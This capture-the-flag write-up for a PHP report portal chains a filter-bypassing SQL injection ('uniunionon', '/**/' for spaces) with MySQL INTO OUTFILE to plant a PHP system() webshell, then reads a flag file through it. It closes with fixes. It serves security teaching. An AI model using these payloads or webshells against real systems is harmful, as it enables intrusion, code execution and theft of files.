# mbudi — writeup

> Spoilers. Full flag in `challenge.yml`.

## Recon

Three pages matter:

- `reports.php?status=` — uses a prepared statement (safe).
- `report.php?id=` — cast to `int` (safe).
- `search.php?q=` — the "legacy" page. Not safe.

`Report::search()` builds the query by string concatenation:

```php
$clean = normalize_term($term);
$sql = "SELECT id, title, status, owner FROM reports
        WHERE title LIKE '%" . $clean . "%' ORDER BY id ASC";
return DB::run($sql);   // raw mysqli_query, no binding
```

## The "sanitizer" and its holes

```php
function normalize_term($term) {
    $term = trim((string)$term);
    $term = str_replace(' ', '', $term);          // strips spaces
    $term = preg_replace('/union/i', '', $term);  // removes "union" ONCE
    $term = str_replace(array(';', '--'), '', $term);
    return $term;
}
```

Every filter is bypassable:

- **No spaces** → use inline comments `/**/` or parentheses instead of spaces.
- **`union` removed once, non-recursively** → write `uniunionon`; after the
  inner `union` is stripped you're left with `union`.
- **`;` and `--` removed** → we don't need statement stacking, and we can use
  `#` or `-- ` alternatives / just close the string with a comment via `#`
  (URL-encoded `%23`).

So a working UNION injection looks like (conceptually):

```
%' uniunionon/**/select/**/1,2,3,4-- -
```

with spaces replaced by `/**/` and `union` written as `uniunionon`.

## Escalation: the FILE privilege

`seed.sql` grants the app user more than it needs:

```sql
GRANT SELECT ON portal.* TO 'portal_app'@'127.0.0.1';
GRANT FILE  ON *.*       TO 'portal_app'@'127.0.0.1';
```

and `my.cnf` leaves `secure_file_priv` **empty**, so `LOAD_FILE()` and
`INTO OUTFILE` are unrestricted.

The hints confirm the direction: *"Read, something is misconfigured"* and
*"Outfile"*.

### Why OUTFILE wins

The flag is `/home/lucia/flag.txt`, mode `400 lucia:lucia`, inside
`/home/lucia` (`750 root:lucia`) — only `lucia` can read it. But:

- **php-fpm runs as `lucia`** (`www.conf`: `user = lucia`).
- The web root has a writable spot: `uploads/` is `mysql:mysql`, mode `0750`,
  and **mysql can write there** via `INTO OUTFILE`.

So drop a PHP webshell into `uploads/` using the SQLi, then hit it over HTTP —
it executes as `lucia` and can read the flag.

```
%' uniunionon/**/select/**/"<?php system($_GET[0]); ?>",2,3,4/**/
    into/**/outfile/**/'/var/www/html/uploads/x.php'-- -
```

Then:

```
GET /uploads/x.php?0=cat /home/lucia/flag.txt
```

## Alternative / red herrings

The seeded report mentions an SSH bastion as user `budi` on an old OpenSSH
8.8p1. `budi`'s shadow password is `*` (locked) and `authorized_keys` is a
placeholder, so that path is a flavor hint (the `*sshole` pun) rather than the
intended solve. The intended chain is **SQLi → `INTO OUTFILE` webshell → read
the flag as `lucia`**.

## Fix

- Use a prepared statement in `search()` like the other pages do.
- Drop `FILE` from the app user's grants; set a real `secure_file_priv`.
- Don't run php-fpm as the user that owns the flag.
